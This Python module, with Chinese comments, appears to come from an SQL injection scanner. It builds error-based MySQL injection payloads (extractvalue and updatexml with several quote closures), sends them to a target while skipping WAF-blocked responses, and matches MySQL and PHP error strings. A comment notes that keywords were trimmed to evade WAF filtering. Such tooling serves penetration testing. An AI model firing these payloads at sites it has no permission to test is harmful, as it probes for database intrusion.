from SQL.SQL_check.SQL_check_boolean_base import send
from SQL.SQL_check.WAF_cheak import WAF_cheak

ERROR_KEYS = [
    # MySQL / MariaDB
    "XPATH syntax error",
    "You have an error in your SQL syntax",
    "Duplicate entry",
    "Unknown column",
    "Truncated incorrect",
    "DOUBLE value is out of range",
    # PHP 运行时（最常泄露 SQL 的地方）
    "Warning: mysqli", "Warning: mysql_", "mysqli_sql_exception",
    "PDOException", "mysql_fetch",
]
CLOSE_SETS = [
    ("1", ""),                                    # 数字型
    ("x'", " and '1'='1"),                        # 单引号
    ('x"', ' and "1"="1'),                        # 双引号
    ("x')", " and ('1'='1"),                      # 单引号+括号
]
#只保留函数名和十六进制，去掉 concat 与 database()，减少被WAF拦的关键词
CARRIERS = [
    "extractvalue(1,0x7e)",
    "updatexml(1,0x7e,1)",
]
ERROR_PAYLOADS = [
    f"{pre} and {carrier}{suf}"
    for carrier in CARRIERS
    for pre, suf in CLOSE_SETS
]

def error_base(request_full):
    """报错注入"""
    base = send(request_full, "1")
    if base is None:
        print("[-] 基准请求失败，请检查格式")
        return False
    if hit_error(base):
        print("[-报错注入-] 基准页本身含SQL报错，无法判定")
        return False

    for p in ERROR_PAYLOADS:
        r = send(request_full, p)
        if r is None or WAF_cheak(r):
            continue

        key = hit_error(r)
        if key:
            print(f"[+报错注入+] 存在报错型SQL注入，关键字:{key}")
            return True

    print("[-报错注入-] 未检测到报错型SQL注入")
    return False

def hit_error(base):
    """返回是否命中报错关键字"""
    for k in ERROR_KEYS:
        if k in base.text:
            return k
    return False
